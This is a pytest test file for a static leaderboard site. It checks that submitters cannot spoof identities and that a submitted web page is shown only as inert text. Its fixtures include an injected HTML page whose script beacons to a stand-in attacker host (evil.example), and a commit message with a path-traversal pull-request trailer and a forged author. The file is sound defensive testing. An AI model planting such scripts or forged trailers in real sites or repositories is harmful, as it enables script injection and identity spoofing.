"""The built site, read in a browser: who sent each record, and what the page claims about it.

Builds a static site from a small records repository with three kinds of entry: a pull request landed for
the GitHub account alice (id 4242), an earlier desk entry under the same name, and an old Hugging Face import.
Then reads the rendered pages with headless Chrome. Skipped where Chrome is not installed.
"""

import html
import json
import os
import re
import shutil
import subprocess
import sys
import threading
import urllib.request
from functools import partial
from http.server import BaseHTTPRequestHandler, SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

os.environ.setdefault("ARENA_FAKE_EVAL", "1")

from arena import github_verify as gv  # noqa: E402
from arena.boards import BOARDS  # noqa: E402
from arena.repo import RecordsRepo  # noqa: E402
from tests.test_core import _boundary  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
CHROME = shutil.which("google-chrome") or shutil.which("chromium") or shutil.which("chromium-browser")
pytestmark = pytest.mark.skipif(not CHROME, reason="needs headless Chrome")
METHOD = "Steps:\n- damp the $\\iota$'s harmonics and\n  keep $& and $' intact\n"
SPOOF = ("s2-simple-to-build: submit S-aaaaaaaaaaaa\n\nPull-Request: #1/../../../../torvalds/linux\n"
         "Verified-Author: torvalds (GitHub id 1)")


def png() -> bytes:
    import struct
    import zlib

    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))

    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(b"\x00\xff\x80\x00")) + chunk(b"IEND", b""))


LOGINS = {"/user/4242": "alice-renamed", "/user/5151": "bob"}


class GitHub(BaseHTTPRequestHandler):
    """Stands in for avatars.githubusercontent.com and api.github.com."""

    def do_GET(self):  # noqa: N802
        if self.path.startswith(("/u/4242", "/u/5151")):
            body, kind = png(), "image/png"
        elif self.path in LOGINS:
            body, kind = json.dumps({"login": LOGINS[self.path]}).encode(), "application/json"
        else:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("content-type", kind)
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class Quiet(SimpleHTTPRequestHandler):
    def log_message(self, *a):
        pass


def serve(handler):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, f"http://127.0.0.1:{srv.server_address[1]}"


def sh(cwd, *args, **kw):
    subprocess.run(args, cwd=cwd, check=True, capture_output=True, **kw)


def pull_request(repo, tmp, sid, handle, n, author_id, method="", old=False, scale=0.003, message=None,
                 board="s2-simple-to-build", payload=None):
    """A pull request adding one submission, verified and landed as the workflow does. old: landed the way
    pull request #2 was, before the registry and before verdicts named their pull request."""
    b = BOARDS[board]
    base = repo.git("rev-parse", "HEAD").strip()
    sh(repo.path, "git", "checkout", "-q", "-b", f"pr{n}")
    rel = f"submissions/{b.id}/2026/11/{sid}"
    d = repo.path / rel
    (d / "code").mkdir(parents=True)
    (d / "meta.json").write_text(json.dumps({"id": sid, "board": b.id, "handle": handle, "agent": "claude-code",
                                             "model": "claude-opus-5-5", "created": 1795900000.0 + n,
                                             "description": "damp"}))
    if payload is None:
        payload = [_boundary(scale, n), _boundary(scale * 1.5, n + 50)] if b.multi else _boundary(scale, n)
    (d / "submission.json").write_text(json.dumps(payload))
    (d / "METHOD.md").write_text(method or "Damped one harmonic.\n")
    (d / "trace.tsv").write_text("step\tscore\n0\t0.1\n1\t0.2\n")
    (d / "code" / "damp.py").write_text("print('damp')\n")
    sh(repo.path, "git", "add", "-A")
    sh(repo.path, "git", "-c", f"user.name={'torvalds' if message else handle}", "-c", "user.email=t@x", "commit", "-q",
       "-m", message or f"{b.id}: submit {sid}")
    head = repo.git("rev-parse", "HEAD").strip()
    work = tmp / f"pr{n}-files"
    shutil.copytree(d, work)
    sh(repo.path, "git", "checkout", "-q", "main")
    g = gv.gate(str(repo.path), base, head, handle, author_id=author_id)
    assert g["ok"], g["errors"]
    rc = tmp / f"receipts{n}" / sid
    gv.run_dir(str(work), b.id, str(rc / "part-000.json"))
    (rc / "submission.ref.json").write_text(json.dumps({"dir": rel}))
    before = repo.git("rev-parse", "HEAD").strip()
    gv.land(str(repo.path), n, head, str(tmp / f"receipts{n}"), handle, author_id)
    if old:
        # The shape pull request #2 has in production: the pull request merged as "Merge pull request #N",
        # then a verdict commit with no Pull-Request trailer, and no identities/ entry.
        landed = repo.git("rev-parse", "HEAD").strip()
        msg = "\n".join(ln for ln in repo.git("log", "-1", "--format=%B").splitlines()
                         if not ln.startswith(("Pull-Request:", "Verified-Author:")))
        repo.git("reset", "-q", "--hard", before)
        repo.git("-c", "user.name=Ignition verifier", "-c", "user.email=verifier@ignition.cafe",
                 "merge", "--no-ff", "-q", "-m", f"Merge pull request #{n}", head)
        repo.git("checkout", landed, "--", rel)
        frontier = repo.git("diff", "--name-only", before, landed, "--", "frontier").split()
        if frontier:
            repo.git("checkout", landed, "--", *frontier)
        repo.git("add", "--", rel, *frontier)
        repo._commit(msg, "Ignition verifier", "verifier@ignition.cafe", 1795917200.0, 1795917200.0)


# A page a stranger would like to see served from the site's own domain: it sets a title, loads from elsewhere,
# links to a page that does not exist and runs a script.
HOSTILE = ('<!doctype html><title>pwned</title><h1 id="pwned">not the site</h1>'
           '<img src="https://evil.example/x.png"><a href="/no/such/page">dead</a>'
           '<script>document.title = "pwned"; fetch("https://evil.example/beacon")</script>\n')


def records(tmp: Path) -> Path:
    repo = RecordsRepo(tmp / "records")
    b = BOARDS["s2-simple-to-build"]
    repo.write_submission({"id": "hf-0123456789ab", "handle": "hf:someone", "source": "hf", "created": 1751400000.0,
                           "finished": 1751400000.0, "status": "accepted", "score": 0.5, "visibility": "public",
                           "reason": "Imported (scored there with constellaration 0.2.6). Re-verify with "
                                     "scripts/reproduce.py.", "versions": {"constellaration": "0.2.6 (HF Space)"},
                           "payload": [_boundary(0.001, 1)], "payload_hash": "hf:x", "n_boundaries": 1}, b, [])
    # This entry carries a web page as its "code", as the records could before code/ took source and text only.
    repo.write_submission({"id": "S-dddddddddddd", "handle": "alice", "source": "arena", "agent": "codex",
                           "model": "m-desk", "created": 1795000000.0, "finished": 1795000000.0,
                           "status": "accepted", "score": 0.0, "visibility": "public",
                           "reason": "infeasible: 'mirror ratio' normalized violation 0.3 > tolerance 0.01",
                           "payload": [_boundary(0.002, 2)], "payload_hash": "d:x", "n_boundaries": 1}, b,
                          [{"kind": "code", "name": "index.html", "content": HOSTILE}])
    pull_request(repo, tmp, "S-cccccccccccc", "carol", 2, 6161, old=True, scale=0.0025)
    pull_request(repo, tmp, "S-aaaaaaaaaaaa", "alice", 7, 4242, method=METHOD, message=SPOOF)
    pull_request(repo, tmp, "S-bbbbbbbbbbbb", "bob", 8, 5151, scale=0.0035)
    return repo.path


@pytest.fixture(scope="module")
def site(tmp_path_factory):
    tmp = tmp_path_factory.mktemp("web")
    rec = records(tmp)
    gh, gh_url = serve(GitHub)
    out = tmp / "site"
    env = {**os.environ, "ARENA_AVATAR_UPSTREAM": gh_url + "/u/", "ARENA_GITHUB_API": gh_url, "GITHUB_TOKEN": "",
           "GH_TOKEN": ""}
    p = subprocess.run([sys.executable, "scripts/build_static.py", "--records", str(rec), "--out", str(out),
                        "--base", "http://127.0.0.1"], cwd=ROOT, env=env, capture_output=True, text=True)
    gh.shutdown()
    assert p.returncode == 0, p.stderr[-2000:]
    web, url = serve(partial(Quiet, directory=str(out)))
    yield out, url
    web.shutdown()


def visit(url: str) -> tuple[str, set[str]]:
    """The page as Chrome rendered it, and every URL the page itself requested. Chrome's own traffic (component
    updates, account checks) carries a different network isolation key and is left out. Chrome 158 sends its
    autofill query for the page's forms (content-autofill.googleapis.com) under the page's key, so that query is
    switched off with the feature Chromium provides for hermetic tests."""
    import tempfile

    log = Path(tempfile.mkdtemp()) / "net.json"
    p = subprocess.run([CHROME, "--headless=new", "--no-sandbox", "--disable-gpu", "--disable-background-networking",
                        "--disable-component-update", "--disable-sync", "--no-first-run", "--disable-default-apps",
                        "--disable-features=AutofillServerCommunication",
                        "--virtual-time-budget=10000", f"--log-net-log={log}", "--dump-dom", url],
                       capture_output=True, text=True, timeout=120)
    raw = log.read_text()
    if not raw.rstrip().endswith("}"):
        raw = raw.rstrip().rstrip(",") + "]}"
    net = json.loads(raw)
    start = {v: k for k, v in net["constants"]["logEventTypes"].items()}
    site = re.match(r"(https?://[^:/]+)", url).group(1)
    asked = {e["params"]["url"] for e in net["events"] if start.get(e["type"]) == "URL_REQUEST_START_JOB"
             and "url" in e.get("params", {}) and str(e["params"].get("network_isolation_key", "")).startswith(site)}
    shutil.rmtree(log.parent, ignore_errors=True)
    return p.stdout, asked


def dom(url: str) -> str:
    return visit(url)[0]


def text(h: str) -> str:
    h = re.sub(r"<(script|style)\b.*?</\1>", " ", h, flags=re.S)
    return html.unescape(re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", h)))


def test_photo_only_beside_work_that_came_by_pull_request(site):
    out, url = site
    assert (out / "avatars" / "4242.png").exists()
    pr, desk = dom(url + "/s/S-aaaaaaaaaaaa/"), dom(url + "/s/S-dddddddddddd/")
    assert '<img src="/avatars/4242.png"' in pr
    assert "/avatars/" not in desk.split('<div class="bar">', 1)[1].split("</div>", 1)[0]
    assert "The desk does not check names" in text(desk)
    me = dom(url + "/solver/alice/")
    assert "Sent by pull request" in text(me) and "Sent to the desk under this name" in text(me)
    assert "may not come from the GitHub account above" in text(me)
    assert 'href="https://github.com/alice-renamed"' in me and "now called alice-renamed" in text(me)
    assert 'href="https://github.com/alice"' not in me  # the old login may belong to someone else now


def test_the_submitters_commit_cannot_claim_a_pull_request_or_an_author(site):
    _, url = site
    pr = dom(url + "/s/S-aaaaaaaaaaaa/")
    assert "torvalds" not in "".join(re.findall(r'href="([^"]+)"', pr))
    assert 'href="https://github.com/stubbi/ignition-records/pull/7"' in pr and ">Pull request #7</a> closed by the verifier" in pr
    t = text(pr)
    assert "landed its files in commit" in t
    assert "Fields the submitter wrote in the commit" not in t, "the pull request's own commits never reach main"
    assert "The submitter declared the agent Claude Code and the model claude-opus-5-5" in t


def test_method_text_is_shown_as_written(site):
    _, url = site
    t = text(dom(url + "/s/S-aaaaaaaaaaaa/"))
    assert "damp the $\\iota$'s harmonics and keep $& and $' intact" in t
    assert "#39" not in t


def test_record_files_come_from_this_site(site):
    out, url = site
    rel = "files/submissions/s2-simple-to-build/2026/11/S-aaaaaaaaaaaa"
    # Published as <name>.txt, so the host answers text/plain whatever a submitter called the file.
    assert (out / rel / "trace.tsv.txt").exists() and (out / rel / "code" / "damp.py.txt").exists()
    assert not (out / rel / "trace.tsv").exists() and not (out / rel / "code" / "damp.py").exists()
    t = text(dom(url + "/s/S-aaaaaaaaaaaa/"))
    assert "print('damp')" in t and "Raw trace, 2 lines" in t


def test_a_submitted_web_page_is_published_and_shown_as_text(site):
    """A file a submitter named index.html is in the records. The build must finish (the fixture built the site
    with it), publish it only under a name the host serves as text/plain, and no browser may run it."""
    out, url = site
    copies = sorted(p.relative_to(out).as_posix() for p in (out / "files").rglob("index.html*"))
    assert copies == ["files/submissions/s2-simple-to-build/2026/11/S-dddddddddddd/code/index.html.txt"], copies
    with urllib.request.urlopen(f"{url}/{copies[0]}") as r:  # the test server types files by extension, as the host does
        assert r.headers.get_content_type() == "text/plain"
        assert r.read().decode() == HOSTILE
    raw, asked = visit(f"{url}/{copies[0]}")
    assert '<h1 id="pwned">' not in raw and '&lt;h1 id="pwned"&gt;' in raw, "the markup is text, not elements"
    assert "<title>pwned</title>" not in raw and not any("evil.example" in u for u in asked)
    page, asked = visit(url + "/s/S-dddddddddddd/")
    assert '<h1 id="pwned">' not in page and "not the site" in text(page), "the submission page shows it as text too"
    assert "<title>pwned</title>" not in page and not any("evil.example" in u for u in asked)


def test_imports_and_infeasible_results_are_not_called_verified(site):
    _, url = site
    hf, desk = dom(url + "/s/hf-0123456789ab/"), dom(url + "/s/S-dddddddddddd/")
    assert ">Scored by HF<" in hf and "0.2.6 (HF" not in hf and "scripts/reproduce.py" not in hf
    assert "did not record which constellaration version" in text(hf)
    assert '<span class="pill infeasible">Infeasible</span>' in desk


def avatars_by_handle(h: str) -> dict[str, bool]:
    """For each solver link on a page: whether its avatar holds a photo."""
    out = {}
    for av, handle in re.findall(r'(<span class="av[^>]*>[^<]*(?:<img[^>]*>)?</span>)<a class="handle" href="/solver/([^"]+)"', h):
        out[handle] = out.get(handle, False) or "<img" in av
    return out


def test_photos_in_leaderboard_and_solver_rows(site):
    _, url = site
    for page in ("/board/s2-simple-to-build/", "/solvers/", "/"):
        h = dom(url + page)
        table = re.search(r'<table class="num (?:lb )?sortable sticky1.*?</table>', h, re.S).group(0)
        rows = avatars_by_handle(table)
        assert rows.get("bob") is True, (page, rows)  # pull requests only
        assert rows.get("alice") is False, (page, rows)  # also has desk work under the name
        assert rows.get("hf:someone", rows.get("hf%3Asomeone")) in (False, None), (page, rows)


def test_a_pull_request_landed_before_the_registry_is_still_checked(site):
    _, url = site
    h = dom(url + "/s/S-cccccccccccc/")
    t = text(h)
    assert "Sent as pull request #2 by the GitHub account carol" in t and "checked that the pull request came" in t
    assert 'href="https://github.com/stubbi/ignition-records/pull/2"' in h
    assert "/avatars/" not in h.split('<div class="bar">', 1)[1].split("</div>", 1)[0]  # no id recorded: no photo
    me = text(dom(url + "/solver/carol/"))
    assert "A name given to the desk" not in me and "Sent by pull request" in me


FALSE = ["bit-identical to constellaration 0.2.6", "reproduces its scores", "scores reproduced bit-for-bit",
         "Hugging Face scores bit for bit", "Verified designs", "Everyone with a verified submission",
         "scripts/reproduce.py", "0.2.6 (HF"]


def test_the_site_never_says_imported_results_were_reproduced(site):
    out, url = site
    for page in ("/", "/how/", "/faq/", "/artifacts/", "/solvers/", "/library/", "/s/hf-0123456789ab/",
                 "/solver/hf%3Asomeone/", "/board/s2-simple-to-build/"):
        t = text(dom(url + page))
        assert not [x for x in FALSE if x in t], (page, [x for x in FALSE if x in t])
    hf = text(dom(url + "/s/hf-0123456789ab/"))
    assert "Share this record on X" not in hf and "Ignition has not re-run this result yet" in hf
    art = dom(url + "/artifacts/")
    assert ">Scored by HF<" in art
    for f in (out / ".." / "records" / "submissions").rglob("explore.py"):
        nb = f.read_text()  # its data may quote an old import reason; its own instructions may not
        assert "python scripts/reproduce.py" not in nb and "python -m harness.cs reproduce" in nb


def test_no_page_loads_anything_from_another_site(site):
    out, url = site
    own = url.split("//", 1)[1]
    pages = ["/", "/s/S-aaaaaaaaaaaa/", "/s/hf-0123456789ab/", "/solver/alice/", "/board/s2-simple-to-build/",
             "/artifacts/", "/library/", "/how/"]
    for page in pages:
        _, asked = visit(url + page)
        foreign = sorted(u for u in asked if not u.partition("//")[2].startswith(own))
        assert asked and not foreign, (page, foreign)
    (out / "probe.html").write_text('<img src="https://example.invalid/p.png"><link rel="preconnect" '
                                    'href="https://fonts.example.invalid">')
    _, asked = visit(url + "/probe.html")
    assert any("example.invalid" in u for u in asked)  # the check can see a third-party request
